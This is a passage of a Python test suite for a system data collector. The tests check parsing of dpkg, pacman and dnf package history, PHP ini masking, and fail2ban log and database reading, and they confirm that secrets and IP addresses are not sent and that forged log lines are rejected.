        self.assertEqual(seen, [b"z.conf", b"\x80.conf", "é.conf".encode()])

    def test_too_many_includes_is_a_gap_not_silence(self):
        lines = b"".join(b"Include = /etc/pacman.d/m%d\n" % i for i in range(70))
        self.write("etc/pacman.conf", b"[core]\n" + lines)
        for i in range(70):
            self.write(f"etc/pacman.d/m{i}", b"Server = x\n")
        records = collect(self.root, ["software"])
        gaps = [r["data"] for r in named(records, "not_examined")]
        self.assertTrue(any(g.get("reason") == "pacman.conf include limit" for g in gaps))


class PackageHistoryTests(FixtureRoot):
    """Package changes from dpkg's and pacman's logs and dnf's history (plan 4.4)."""

    DPKG_LOG = (
        b"2026-10-23 18:20:01 startup archives unpack\n"
        b"2026-10-23 18:20:02 upgrade php8.3-fpm:amd64"
        b" 8.3.6-0ubuntu0.24.04.5 8.3.6-0ubuntu0.24.04.6\n"
        b"2026-10-23 18:20:02 status half-configured php8.3-fpm:amd64 8.3.6-0ubuntu0.24.04.6\n"
        b"2026-10-24 09:00:00 install nginx:amd64 <none> 1.24.0-2ubuntu7\n"
        b"2026-10-25 10:00:00 remove telnet:amd64 0.17-44build1 <none>\n"
        b"garbage line\n"
    )

    def test_dpkg_log_and_its_rotated_copies(self):
        self.write("var/log/dpkg.log", self.DPKG_LOG)
        older = b"2026-09-01 08:00:00 install php8.3-fpm:amd64 <none> 8.3.6-0ubuntu0.24.04.4\n"
        self.write("var/log/dpkg.log.2.gz", gzip.compress(older), age_days=40)
        self.write("var/log/dpkg.log.13.gz", gzip.compress(older), age_days=500)  # too old
        records = collect(self.root, ["software"])
        changes = [r["data"] for r in named(records, "package_change")]
        self.assertEqual(
            [(c["action"], c["name"], c["previous"], c["version"]) for c in changes],
            [
                ("install", "php8.3-fpm", None, "8.3.6-0ubuntu0.24.04.4"),
                ("upgrade", "php8.3-fpm", "8.3.6-0ubuntu0.24.04.5", "8.3.6-0ubuntu0.24.04.6"),
                ("install", "nginx", None, "1.24.0-2ubuntu7"),
                ("remove", "telnet", "0.17-44build1", None),
            ],
        )
        self.assertEqual(changes[1]["local_time"], "2026-10-23 18:20:02")
        self.assertEqual(changes[1]["arch"], "amd64")
        self.assertEqual(sources(records), {})  # parsed here; no line of the log is sent

    def test_pacman_log_and_its_rotated_copies(self):
        self.write(
            "var/log/pacman.log",
            b"[2026-12-13T15:39:30-0800] [PACMAN] Running 'pacman -S go'\n"
            b"[2026-12-13T15:39:46-0800] [ALPM] installed go (2:1.27.4-1)\n"
            b"[2026-12-13T15:40:23-0800] [ALPM] upgraded mailpit (1.34.1-1 -> 1.35.0-1)\n"
            b"[2026-12-13T15:41:00-0800] [ALPM] downgraded zsh (5.10-1 -> 5.9-5)\n"
            b"[2026-12-13T15:42:00+0000] [ALPM] reinstalled sudo (1.9.17.p2-7)\n"
            b"[2026-12-13T15:43:00+0000] [ALPM] removed telnet (0.17-1)\n"
            b"[2026-12-13T15:43:01+0000] [ALPM] running 'systemd-sysusers.hook'...\n"
            b"[2019-01-01 12:00] [ALPM] installed old (1-1)\n"
            b"garbage\n",
        )
        older = b"[2026-11-01T08:00:00+0000] [ALPM] installed nginx (1.28.0-1)\n"
        self.write("var/log/pacman.log.1.gz", gzip.compress(older), age_days=40)
        self.write("var/log/pacman.log.9.gz", gzip.compress(older), age_days=500)  # too old
        records = collect(self.root, ["software"])
        changes = [r["data"] for r in named(records, "package_change")]
        self.assertEqual(
            [(c["action"], c["name"], c["previous"], c["version"]) for c in changes],
            [
                ("install", "nginx", None, "1.28.0-1"),
                ("install", "go", None, "2:1.27.4-1"),
                ("upgrade", "mailpit", "1.34.1-1", "1.35.0-1"),
                ("downgrade", "zsh", "5.10-1", "5.9-5"),
                ("reinstall", "sudo", None, "1.9.17.p2-7"),
                ("remove", "telnet", "0.17-1", None),
            ],
        )
        self.assertEqual(changes[1]["time"], "2026-12-13T23:39:46+00:00")  # sent as UTC
        self.assertEqual(changes[1]["manager"], "pacman")
        self.assertEqual(sources(records), {})  # parsed here; no line of the log is sent
        self.assertEqual(named(records, "package_history_absent"), [])

    def test_an_over_long_log_line_never_forges_a_change(self):
        # A scriptlet's line exactly 1024 bytes long, then a fake entry on the same line: read
        # in 1024-byte pieces, its rest would look like a line of its own.
        padded = (b"[2026-12-13T15:39:00+0000] [ALPM-SCRIPTLET] " + b"x" * 1024)[:1024]
        forged = b"[2026-12-13T15:39:46+0000] [ALPM] removed openssl (3.0.0-1)\n"
        self.write(
            "var/log/pacman.log",
            padded + forged + b"[2026-12-13T15:40:00+0000] [ALPM] installed real (1-1)\n",
        )
        self.write("var/log/pacman.log.1.zst", b"(zstd bytes)")
        records = collect(self.root, ["software"])
        self.assertEqual([c["data"]["name"] for c in named(records, "package_change")], ["real"])
        gaps = {r["data"]["path"]: r["data"] for r in named(records, "not_examined")}
        self.assertIn("zstd", gaps["/var/log/pacman.log.1.zst"]["reason"])

    def test_dnf_history_read_without_writing(self):
        import sqlite3

        db = Path(self.root, "var/lib/dnf/history.sqlite")
        db.parent.mkdir(parents=True)
        connection = sqlite3.connect(db)
        connection.executescript(
            "CREATE TABLE trans (id INTEGER PRIMARY KEY, dt_begin INTEGER);"
            "CREATE TABLE trans_item (id INTEGER PRIMARY KEY, trans_id INTEGER, item_id INTEGER,"
            " action INTEGER, state INTEGER);"
            "CREATE TABLE rpm (item_id INTEGER PRIMARY KEY, name TEXT, epoch INTEGER,"
            " version TEXT, release TEXT, arch TEXT);"
        )
        began = int(NOW - 5 * DAY)
        connection.execute("INSERT INTO trans VALUES (1, ?)", (began,))
        connection.execute("INSERT INTO trans VALUES (2, ?)", (int(NOW - 900 * DAY),))
        rows = [
            (1, 1, 1, 6, 1, "php-fpm", 0, "8.3.15", "1.el9_6", "x86_64"),  # upgrade, done
            (2, 1, 2, 7, 1, "php-fpm", 0, "8.3.14", "1.el9", "x86_64"),  # what it replaced
            (3, 1, 3, 1, 2, "nmap", 3, "7.92", "1.el9", "x86_64"),  # failed: skipped
            (4, 1, 4, 1, 1, "bind", 32, "9.16", "2.el9", "x86_64"),  # install, epoch
            (5, 2, 5, 1, 1, "old", 0, "1", "1", "noarch"),  # too old
        ]
        for item, trans, rpm_id, action, state, name, epoch, version, release, arch in rows:
            connection.execute("INSERT INTO trans_item VALUES (?, ?, ?, ?, ?)",
                               (item, trans, rpm_id, action, state))  # fmt: skip
            connection.execute("INSERT INTO rpm VALUES (?, ?, ?, ?, ?, ?)",
                               (rpm_id, name, epoch, version, release, arch))  # fmt: skip
        connection.commit()
        connection.close()
        before = sorted(os.listdir(db.parent))
        records = collect(self.root, ["software"])
        changes = [r["data"] for r in named(records, "package_change")]
        self.assertEqual(
            [(c["action"], c["name"], c["version"], c["previous"]) for c in changes],
            [
                ("upgrade", "php-fpm", "8.3.15-1.el9_6", "8.3.14-1.el9"),
                ("install", "bind", "32:9.16-2.el9", None),
            ],
        )
        self.assertTrue(
            changes[0]["time"].startswith(
                datetime.datetime.fromtimestamp(began, datetime.timezone.utc).strftime("%Y-%m-%d")
            )
        )
        self.assertEqual(sorted(os.listdir(db.parent)), before)  # no -wal, -shm or journal

    def test_the_version_an_update_in_dnfs_history_replaced(self):
        """Rows as dnf writes them: a version replaced is its own row in the same transaction."""
        rows = [
            # when, action, name, epoch, version, release, arch, transaction
            (100, 7, "a", 0, "1", "1.el9", "x86_64", 1),
            (100, 6, "a", 1, "2", "1.el9", "x86_64", 1),
            (100, 7, "a", 0, "1", "2.el9", "i686", 1),
            (100, 6, "a", 1, "2", "1.el9", "i686", 1),
            (200, 2, "a", 1, "1", "9.el9", "x86_64", 2),
            (200, 3, "a", 1, "2", "1.el9", "x86_64", 2),
            (300, 6, "b", 0, "2", "1.el9", "noarch", 3),  # was for one architecture
            (300, 7, "b", 2, "1", "1.el9", "x86_64", 3),
            (400, 6, "c", 0, "2", "1.el9", "noarch", 4),  # was for two, of two versions
            (400, 7, "c", 0, "1", "1.el9", "x86_64", 4),
            (400, 7, "c", 0, "1", "2.el9", "i686", 4),
            (500, 6, "a", 1, "3", "1.el9", "x86_64", 5),  # no row for it in this transaction
            (600, 9, "a", 1, "3", "1.el9", "x86_64", 6),
            (600, 8, "b", 0, "2", "1.el9", "noarch", 6),
            (700, 6, "d", 0, "2", "1.el9", "x86_64", 7),
            (700, 7, "d", b"?", "1", "1.el9", "x86_64", 7),  # not what dnf writes
            (700, 7, b"d", 0, "1", "1.el9", "x86_64", 7),
            # As libdnf writes a removal when another of that name is installed.
            (800, 6, "e", 0, "2", "1.el9", "x86_64", 8),
            (800, 7, "e", 0, "1", "1.el9", "x86_64", 8),
            (800, 7, "e", 0, "1", "1.el9", "i686", 8),
            (900, 1, "kernel-core", 0, "5", "3.el9", "x86_64", 9),
            (900, 7, "kernel-core", 0, "5", "1.el9", "x86_64", 9),
        ]
        sent = []
        run = types.SimpleNamespace(check_time=lambda: None)
        load_collector(self.root)._dnf_changes(run, rows, sent.append)
        self.assertEqual(
            [(c["action"], c["name"], c["arch"], c["previous"], c["version"]) for c in sent],
            [
                ("upgrade", "a", "x86_64", "1-1.el9", "1:2-1.el9"),
                ("upgrade", "a", "i686", "1-2.el9", "1:2-1.el9"),
                ("downgrade", "a", "x86_64", "1:2-1.el9", "1:1-9.el9"),
                ("upgrade", "b", "noarch", "2:1-1.el9", "2-1.el9"),
                ("upgrade", "c", "noarch", None, "2-1.el9"),
                ("upgrade", "a", "x86_64", None, "1:3-1.el9"),
                ("reinstall", "a", "x86_64", None, "1:3-1.el9"),
                ("remove", "b", "noarch", "2-1.el9", None),
                ("upgrade", "d", "x86_64", None, "2-1.el9"),
                ("upgrade", "e", "x86_64", "1-1.el9", "2-1.el9"),
                ("remove", "e", "i686", "1-1.el9", None),
                ("install", "kernel-core", "x86_64", None, "5-3.el9"),
                ("remove", "kernel-core", "x86_64", "5-1.el9", None),
            ],
        )

    def test_no_history_is_said(self):
        records = collect(self.root, ["software"])
        self.assertEqual(len(named(records, "package_history_absent")), 1)


class PhpIniTests(FixtureRoot):
    """PHP's ini files, directives only (plan 4.4, decision D4)."""

    def test_only_directives_and_sections_are_sent_masked(self):
        secret = "sk-ant-api03-" + "a" * 60
        self.write(
            "etc/php/8.3/fpm/php.ini",
            (
                "[PHP]\n; a comment about engine\nengine = On\n\n"
                "#another comment\n[Session]\nsession.upload_progress.enabled = On\n"
                f"mail.api_key = {secret}\n"
            ).encode(),
        )
        self.write(
            "etc/php/8.3/mods-available/opcache.ini", b"; priority=10\nzend_extension=opcache.so\n"
        )
        os.makedirs(Path(self.root, "etc/php/8.3/fpm/conf.d"))
        os.symlink("/etc/php/8.3/mods-available/opcache.ini",
                   Path(self.root, "etc/php/8.3/fpm/conf.d/10-opcache.ini"))  # fmt: skip
        self.write("etc/php/8.3/cli/php.ini", b"engine = Off\n")  # the CLI isn't web-facing
        records = collect(self.root, ["web_logs"])
        sent = sources(records)
        ini = sent["/etc/php/8.3/fpm/php.ini"][1].decode()
        expected = ["[PHP]", "engine = On", "[Session]", "session.upload_progress.enabled = On"]
        self.assertEqual(ini.splitlines()[:4], expected)
        self.assertNotIn("comment", ini)
        self.assertNotIn(secret, ini)
        # A linked one is sent under its target's name; the link is a record.
        opcache = sent["/etc/php/8.3/mods-available/opcache.ini"][1]
        self.assertEqual(opcache, b"zend_extension=opcache.so\n")
        [link] = named(records, "config_link")
        self.assertEqual(link["data"]["path"], "/etc/php/8.3/fpm/conf.d/10-opcache.ini")
        self.assertNotIn("/etc/php/8.3/cli/php.ini", sent)

    def test_rhel_layout(self):
        self.write("etc/php.ini", b"[PHP]\nexpose_php = Off\n")
        self.write("etc/php.d/20-session.ini", b"session.upload_progress.enabled = Off\n")
        sent = sources(collect(self.root, ["web_logs"]))
        self.assertEqual(sent["/etc/php.ini"][1], b"[PHP]\nexpose_php = Off\n")
        self.assertIn("/etc/php.d/20-session.ini", sent)

    def test_arch_layout(self):
        # Arch's one PHP: /etc/php itself, its FPM settings beside it.
        self.write("etc/php/php.ini", b"[PHP]\nexpose_php = Off\n")
        self.write("etc/php/conf.d/x.ini", b"session.upload_progress.enabled = Off\n")
        self.write("etc/php/php-fpm.conf", b"[global]\ninclude=/etc/php/php-fpm.d/*.conf\n")
        self.write("etc/php/php-fpm.d/www.conf", b"[www]\nuser = http\n")
        sent = sources(collect(self.root, ["web_logs"]))
        self.assertEqual(sent["/etc/php/php.ini"][1], b"[PHP]\nexpose_php = Off\n")
        for name in (
            "/etc/php/conf.d/x.ini",
            "/etc/php/php-fpm.conf",
            "/etc/php/php-fpm.d/www.conf",
        ):
            self.assertIn(name, sent)  # fmt: skip


def f2b_local(seconds_ago):
    """A fail2ban log time for that many seconds ago, as fail2ban writes it (local time)."""
    return time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(int(NOW) - seconds_ago))


def f2b_line(seconds_ago, logger, level, message):
    when = f2b_local(seconds_ago)
    return f"{when},123 {logger:<24}[871]: {level:<7} {message}\n".encode()


def f2b_iso(seconds_ago):
    return datetime.datetime.fromtimestamp(
        int(NOW) - seconds_ago, datetime.timezone.utc
    ).isoformat()


class Fail2banHistoryTests(FixtureRoot):
    """fail2ban's starts and bans from its own log (GHSA-wvwj-88xw-vgqw): the time, jail and
    kind of each, never an address."""

    def setUp(self):
        super().setUp()
        # The fixtures write local times from the real clock: in UTC no hour happens twice, so
        # they can't flake once a year. The test that wants such an hour sets its own zone.
        if hasattr(time, "tzset"):
            old = os.environ.get("TZ")

            def restore():
                if old is None:
                    os.environ.pop("TZ", None)
                else:
                    os.environ["TZ"] = old
                time.tzset()

            self.addCleanup(restore)
            os.environ["TZ"] = "UTC"
            time.tzset()

    def entries(self, records):
        return [r["data"] for r in named(records, "fail2ban_entry")]

    def summary(self, records):
        [found] = named(records, "fail2ban_log")
        return found["data"]

    def test_starts_bans_and_unbans_without_addresses(self):
        older = f2b_line(9 * DAY, "fail2ban.server", "INFO", "Starting Fail2ban v1.0.2")
        older += f2b_line(9 * DAY - 60, "fail2ban.actions", "NOTICE", "[sshd] Ban 203.0.113.9")
        self.write("var/log/fail2ban.log.2.gz", gzip.compress(older), age_days=8)
        rotated = f2b_line(5 * DAY, "fail2ban.actions", "NOTICE", "[sshd] Unban 203.0.113.9")
        rotated += f2b_line(5 * DAY - 5, "fail2ban.server", "INFO", "Exiting Fail2ban")
        self.write("var/log/fail2ban.log.1", rotated, age_days=4)
        live = f2b_line(3600, "fail2ban.server", "INFO", "Starting Fail2ban v1.0.2")
        live += f2b_line(3590, "fail2ban.filter", "INFO", "[sshd] Found 198.51.100.7")
        live += f2b_line(3580, "fail2ban.actions", "NOTICE", "[sshd] Restore Ban 198.51.100.7")
        live += f2b_line(60, "fail2ban.actions", "NOTICE", "[nginx-limit.req] Ban 198.51.100.8")
        live += f2b_line(50, "fail2ban.actions", "NOTICE", "[sshd] 198.51.100.8 already banned")
        live += b"not a fail2ban line\n"
        self.write("var/log/fail2ban.log", live)
        records = collect(self.root, ["network"])
        self.assertEqual(
            [(e["action"], e["jail"], e["time"]) for e in self.entries(records)],
            [
                ("start", None, f2b_iso(9 * DAY)),
                ("ban", "sshd", f2b_iso(9 * DAY - 60)),
                ("unban", "sshd", f2b_iso(5 * DAY)),
                ("stop", None, f2b_iso(5 * DAY - 5)),
                ("start", None, f2b_iso(3600)),
                ("restore_ban", "sshd", f2b_iso(3580)),
                ("ban", "nginx-limit.req", f2b_iso(60)),
            ],
        )
        self.assertEqual(self.entries(records)[0]["local_time"], f2b_local(9 * DAY))
        summary = self.summary(records)
        self.assertEqual(
            summary["files"],
            ["/var/log/fail2ban.log.2.gz", "/var/log/fail2ban.log.1", "/var/log/fail2ban.log"],
        )
        self.assertEqual(summary["complete_from"], f2b_iso(9 * DAY))
        self.assertFalse(summary["cut"])
        sent = json.dumps(records)
        self.assertNotIn("203.0.113.9", sent)
        self.assertNotIn("198.51.100", sent)
        self.assertNotIn("/var/log/fail2ban.log", sources(records))  # parsed here, not sent

    def test_no_log(self):
        summary = self.summary(collect(self.root, ["network"]))
        self.assertEqual(summary["files"], [])
        self.assertIsNone(summary["complete_from"])
        self.assertFalse(summary["cut"])

    def test_complete_only_from_the_window(self):
        line = f2b_line(60 * DAY, "fail2ban.server", "INFO", "Starting Fail2ban v1.0.2")
        line += f2b_line(60, "fail2ban.actions", "NOTICE", "[sshd] Ban 203.0.113.9")
        self.write("var/log/fail2ban.log", line)
        records = collect(self.root, ["network"], days=30)
        self.assertEqual([e["action"] for e in self.entries(records)], ["ban"])
        complete = datetime.datetime.fromisoformat(self.summary(records)["complete_from"])
        # By the clock now: NOW is when this file was loaded, minutes ago on a busy runner.
        window = datetime.datetime.fromtimestamp(time.time() - 31 * DAY, datetime.timezone.utc)
        self.assertLess(abs((complete - window).total_seconds()), 60)

    def test_a_long_lines_piece_is_never_a_line(self):
        disguised = f2b_line(60, "fail2ban.actions", "NOTICE", "[sshd] Ban 203.0.113.9")
        long = f2b_line(120, "fail2ban.filter", "INFO", "x" * 4096 + disguised.decode())
        self.write("var/log/fail2ban.log", long)
        records = collect(self.root, ["network"])
        self.assertEqual(self.entries(records), [])

    def test_the_newest_kept_and_complete_from_the_first_kept(self):
        log = b"".join(
            f2b_line(1000 - n, "fail2ban.actions", "NOTICE", "[sshd] Ban 203.0.113.9")
            for n in range(5)
        )
        self.write("var/log/fail2ban.log", log)
        collector = load_collector(self.root)
        collector.MAX_FAIL2BAN_ENTRIES = 2
        out = io.BytesIO()
        collector.main(settings(["network"]), out=out)
        records = [json.loads(line) for line in gzip.decompress(out.getvalue()).splitlines()]
        self.assertEqual([e["time"] for e in self.entries(records)], [f2b_iso(997), f2b_iso(996)])
        summary = self.summary(records)
        self.assertEqual(summary["complete_from"], f2b_iso(997))
        self.assertEqual((summary["kept"], summary["found"]), (2, 5))

    def test_a_copy_that_cant_be_read_says_so(self):
        self.write("var/log/fail2ban.log.2.gz", b"not gzip at all", age_days=8)
        self.write("var/log/fail2ban.log", f2b_line(60, "fail2ban.server", "INFO", "Starting"))
        records = collect(self.root, ["network"])
        self.assertTrue(self.summary(records)["cut"])

    def test_a_link_isnt_followed(self):
        start = f2b_line(60, "fail2ban.server", "INFO", "Starting Fail2ban v1.0.2")
        target = self.write("var/tmp/elsewhere.log", start)
        Path(self.root, "var/log").mkdir(parents=True, exist_ok=True)
        os.symlink(target, Path(self.root, "var/log/fail2ban.log"))
        records = collect(self.root, ["network"])
        self.assertEqual(self.entries(records), [])
        self.assertEqual(self.summary(records)["files"], [])

    def run_with(self, **constants):
        collector = load_collector(self.root)
        for name, value in constants.items():
            setattr(collector, name, value)
        out = io.BytesIO()
        collector.main(settings(["network"]), out=out)
        return [json.loads(line) for line in gzip.decompress(out.getvalue()).splitlines()]

    def test_any_jails_ban_counts_and_only_a_plain_name_is_sent(self):
        names = ["sshd:2222", "my jail", "ssh/x", "j" * 65, "é", "", "a]b", "k" * 300]
        log = b"".join(
            f2b_line(600 - n, "fail2ban.actions", "NOTICE", f"[{name}] Ban 203.0.113.9")
            for n, name in enumerate(names)
        )
        log += f2b_line(10, "fail2ban.actions", "NOTICE", "[sshd] Ban 203.0.113.9")
        self.write("var/log/fail2ban.log", log)
        entries = self.entries(collect(self.root, ["network"]))
        self.assertEqual([e["action"] for e in entries], ["ban"] * 9)
        self.assertEqual([e["jail"] for e in entries], [None] * 8 + ["sshd"])
        self.assertEqual({e["pid"] for e in entries}, {871})
        self.assertNotIn("203.0.113.9", json.dumps(entries))

    def test_fail2ban_0_11s_lines(self):
        # Ubuntu 22.04's fail2ban 0.11.2, as it writes them.
        when = f2b_local(120).encode()
        log = (
            when + b",412 fail2ban.server         [1203]: INFO    Starting Fail2ban v0.11.2\n"
            + when + b",977 fail2ban.actions        [1203]: NOTICE  [sshd] Restore Ban"
            b" 203.0.113.9\n"
        )  # fmt: skip
        self.write("var/log/fail2ban.log", log)
        entries = self.entries(collect(self.root, ["network"]))
        self.assertEqual(
            [(e["action"], e["jail"], e["pid"]) for e in entries],
            [("start", None, 1203), ("restore_ban", "sshd", 1203)],
        )

    def test_a_copy_numbered_like_a_date_is_read_but_not_counted_among_the_numbered(self):
        # A dateformat like `.%Y%m%d`: read, with no gap looked for up to it.
        ban = f2b_line(3 * DAY, "fail2ban.actions", "NOTICE", "[sshd] Ban 203.0.113.9")
        self.write("var/log/fail2ban.log.20261130", ban, age_days=1)
        self.write("var/log/fail2ban.log.1001", ban, age_days=1)
        self.write("var/log/fail2ban.log.1", ban, age_days=1)
        self.write("var/log/fail2ban.log", f2b_line(60, "fail2ban.server", "INFO", "Exiting"))
        records = collect(self.root, ["network"])
        summary = self.summary(records)
        self.assertIn("/var/log/fail2ban.log.20261130", summary["files"])
        self.assertEqual(summary["missing"], [])
        self.assertFalse(summary["cut"])
        self.assertEqual([e["action"] for e in self.entries(records)], ["ban"] * 3)
        # Within the cap, a gap still counts.
        self.write("var/log/fail2ban.log.1000", ban, age_days=1)
        summary = self.summary(collect(self.root, ["network"]))
        self.assertTrue(summary["cut"])
        self.assertEqual(  # the first few are named
            summary["missing"][:2], ["/var/log/fail2ban.log.2", "/var/log/fail2ban.log.3"]
        )

    def test_dateext_copies_and_a_numbered_copy_missing_from_the_middle(self):
        ban = f2b_line(3 * DAY, "fail2ban.actions", "NOTICE", "[sshd] Ban 203.0.113.9")
        self.write("var/log/fail2ban.log-20261101.gz", gzip.compress(ban), age_days=2)
        self.write("var/log/fail2ban.log", f2b_line(60, "fail2ban.server", "INFO", "Exiting"))
        records = collect(self.root, ["network"])
        self.assertEqual([e["action"] for e in self.entries(records)], ["ban"])
        self.assertIn("/var/log/fail2ban.log-20261101.gz", self.summary(records)["files"])
        self.assertFalse(self.summary(records)["cut"])
        # A dateformat with dashes names them so too, compressed or not; read, and not taken
        # for numbered copies.
        self.write("var/log/fail2ban.log-2026-11-02", ban, age_days=1)
        self.write("var/log/fail2ban.log-2026-11-03.gz", gzip.compress(ban), age_days=1)
        for name in ("fail2ban.log.2026-11-04", "fail2ban.log-2026-11-05.bak"):  # not dateext's
            self.write(f"var/log/{name}", ban, age_days=1)
        records = collect(self.root, ["network"])
        summary = self.summary(records)
        self.assertIn("/var/log/fail2ban.log-2026-11-02", summary["files"])
        self.assertIn("/var/log/fail2ban.log-2026-11-03.gz", summary["files"])
        self.assertNotIn("/var/log/fail2ban.log.2026-11-04", summary["files"])
        self.assertNotIn("/var/log/fail2ban.log-2026-11-05.bak", summary["files"])
        self.assertEqual([e["action"] for e in self.entries(records)], ["ban"] * 3)
        self.assertFalse(summary["cut"])
        self.assertEqual(summary["missing"], [])
        for name in ("fail2ban.log-2026-11-02", "fail2ban.log-2026-11-03.gz",
                     "fail2ban.log.2026-11-04", "fail2ban.log-2026-11-05.bak"):  # fmt: skip
            os.remove(os.path.join(self.root, "var/log", name))
        # .1 and .3 but no .2: whatever .2 held is gone.
        self.write("var/log/fail2ban.log.1", ban, age_days=1)
        self.write("var/log/fail2ban.log.3.gz", gzip.compress(ban), age_days=3)
        summary = self.summary(collect(self.root, ["network"]))
        self.assertTrue(summary["cut"])
        self.assertEqual(summary["missing"], ["/var/log/fail2ban.log.2"])

    def test_a_compression_this_python_cant_open_is_a_cut(self):
        self.write("var/log/fail2ban.log.2.xz", b"\xfd7zXZ\x00", age_days=2)
        self.write("var/log/fail2ban.log.1", b"", age_days=1)
        self.write("var/log/fail2ban.log", b"")
        openers = load_collector(self.root)._OPENERS
        records = self.run_with(_OPENERS={k: v for k, v in openers.items() if k != ".xz"})
        self.assertTrue(self.summary(records)["cut"])
        examined = [r["data"]["path"] for r in named(records, "not_examined")]
        self.assertIn("/var/log/fail2ban.log.2.xz", examined)

    def test_each_file_and_all_of_them_are_capped(self):
        line = f2b_line(60, "fail2ban.actions", "NOTICE", "[sshd] Ban 203.0.113.9")
        self.write("var/log/fail2ban.log", line * 50)
        records = self.run_with(FAIL2BAN_LOG_BYTES=len(line) * 10)
        self.assertTrue(self.summary(records)["cut"])
        self.assertTrue(named(records, "listing_truncated"))
        self.write("var/log/fail2ban.log.1", line * 5, age_days=1)
        records = self.run_with(FAIL2BAN_TOTAL_BYTES=len(line) * 8)
        self.assertTrue(self.summary(records)["cut"])

    def test_out_of_its_time_share_it_says_cut_and_the_module_goes_on(self):
        self.write("var/log/fail2ban.log", f2b_line(60, "fail2ban.server", "INFO", "Exiting"))
        records = self.run_with(FAIL2BAN_TIME_SHARE=0.0)
        self.assertEqual(named(records, "phase_time_limit")[0]["data"]["phase"], "fail2ban_log")
        self.assertTrue(self.summary(records)["cut"])

    def f2b_db(self, bans=(), bips=(), with_bips=True):
        import sqlite3

        db = Path(self.root, "var/lib/fail2ban/fail2ban.sqlite3")
        db.parent.mkdir(parents=True, exist_ok=True)
        connection = sqlite3.connect(db)
        # fail2ban 1.x's own tables (0.10 and earlier have no bips).
        connection.execute(
            "CREATE TABLE bans (jail TEXT NOT NULL, ip TEXT, timeofban INTEGER NOT NULL,"
            " bantime INTEGER NOT NULL, bancount INTEGER NOT NULL default 1, data JSON)"
        )
        connection.executemany("INSERT INTO bans VALUES (?, ?, ?, 600, 1, '{}')", bans)
        if with_bips:
            connection.execute(
                "CREATE TABLE bips (ip TEXT NOT NULL, jail TEXT NOT NULL, timeofban INTEGER NOT"
                " NULL, bantime INTEGER NOT NULL, bancount INTEGER NOT NULL default 1, data JSON)"
            )
            connection.executemany("INSERT INTO bips VALUES (?, ?, ?, 600, 1, '{}')", bips)
        connection.commit()
        connection.close()
        return db

    def database(self, records):
        [found] = named(records, "fail2ban_db")
        return found["data"]

    def test_the_databases_newest_ban_and_nothing_else(self):
        older, newer = int(NOW) - 3 * DAY, int(NOW) - 600
        db = self.f2b_db(
            bans=[("sshd", "203.0.113.9", older), ("sshd", "198.51.100.7", older + 60)],
            bips=[("198.51.100.8", "nginx", newer)],
        )
        before = (db.read_bytes(), db.stat().st_mtime_ns)
        records = collect(self.root, ["network"])
        found = self.database(records)
        self.assertEqual((found["found"], found["read"], found["pending"]), (True, True, False))
        self.assertEqual(found["newest_ban"], f2b_iso(600))
        sent = json.dumps(records)
        self.assertNotIn("203.0.113.9", sent)
        self.assertNotIn("198.51.100", sent)
        # Read without writing: the same bytes and time, and nothing made beside it.
        self.assertEqual((db.read_bytes(), db.stat().st_mtime_ns), before)
        self.assertEqual(sorted(os.listdir(db.parent)), ["fail2ban.sqlite3"])

    def test_an_older_fail2ban_without_bips_and_one_with_no_bans(self):
        self.f2b_db(bans=[("sshd", "203.0.113.9", int(NOW) - 60)], with_bips=False)
        found = self.database(collect(self.root, ["network"]))
        self.assertEqual((found["read"], found["newest_ban"]), (True, f2b_iso(60)))
        os.unlink(Path(self.root, "var/lib/fail2ban/fail2ban.sqlite3"))
        self.f2b_db()
        found = self.database(collect(self.root, ["network"]))
        self.assertEqual((found["read"], found["newest_ban"]), (True, None))

    def test_no_database_or_a_link_to_one(self):
        found = self.database(collect(self.root, ["network"]))
        self.assertEqual((found["found"], found["read"]), (False, False))
        real = self.f2b_db(bans=[("sshd", "203.0.113.9", int(NOW) - 60)])
        moved = real.with_name("elsewhere.sqlite3")
        real.rename(moved)
        os.symlink(moved, real)
        found = self.database(collect(self.root, ["network"]))
        self.assertEqual((found["found"], found["read"], found["newest_ban"]), (False, False, None))

    def test_changes_waiting_beside_it_are_pending(self):
        db = self.f2b_db(bans=[("sshd", "203.0.113.9", int(NOW) - 60)])
        Path(str(db) + "-wal").write_bytes(b"\x00" * 32)
        self.assertTrue(self.database(collect(self.root, ["network"]))["pending"])
        os.unlink(str(db) + "-wal")
        Path(str(db) + "-journal").write_bytes(b"")  # empty: nothing waiting
        self.assertFalse(self.database(collect(self.root, ["network"]))["pending"])
        Path(str(db) + "-journal").write_bytes(b"\x00" * 512)  # a rollback journal left behind
        self.assertTrue(self.database(collect(self.root, ["network"]))["pending"])

    def test_a_time_no_date_can_show_is_not_read(self):
        self.f2b_db(bans=[("sshd", "203.0.113.9", 1e20)])  # a real: no integer is that big
        found = self.database(collect(self.root, ["network"]))
        self.assertEqual((found["read"], found["newest_ban"]), (False, None))

    def test_no_sqlite3_or_a_path_that_changes_leaves_it_not_read_and_the_module_goes_on(self):
        self.f2b_db(bans=[("sshd", "203.0.113.9", int(NOW) - 60)])
        collector = load_collector(self.root)

        def gone(run, database):
            raise OSError("the path changed")

        collector.sqlite_readonly = gone
        out = io.BytesIO()
        collector.main(settings(["network"]), out=out)
        records = [json.loads(line) for line in gzip.decompress(out.getvalue()).splitlines()]
        found = self.database(records)
        self.assertEqual((found["found"], found["read"]), (True, False))
        self.assertEqual(records[-1]["modules"]["network"]["status"], "ok")

    def test_a_crafted_database_is_not_read(self):
        import sqlite3

        db = Path(self.root, "var/lib/fail2ban/fail2ban.sqlite3")
        db.parent.mkdir(parents=True)
        connection = sqlite3.connect(db)
        connection.execute("CREATE TABLE real (timeofban INTEGER)")
        connection.execute("CREATE VIEW bans AS SELECT timeofban FROM real")
        connection.commit()
        connection.close()
        found = self.database(collect(self.root, ["network"]))
        self.assertEqual((found["found"], found["read"]), (True, False))
        os.unlink(db)
        self.f2b_db(bans=[("sshd", "203.0.113.9", "yesterday")])
        found = self.database(collect(self.root, ["network"]))
        self.assertEqual((found["read"], found["newest_ban"]), (False, None))
        os.unlink(db)
        self.write("var/lib/fail2ban/fail2ban.sqlite3", b"not a database at all " * 100)
        records = collect(self.root, ["network"])
        self.assertFalse(self.database(records)["read"])
        examined = [r["data"]["path"] for r in named(records, "not_examined")]
        self.assertIn("/var/lib/fail2ban/fail2ban.sqlite3", examined)

    def test_an_hour_that_happens_twice_reads_the_later_and_says_so(self):
        if not hasattr(time, "tzset"):
            self.skipTest("no time.tzset here")
        old = os.environ.get("TZ")

        def restore():
            if old is None:
                os.environ.pop("TZ", None)
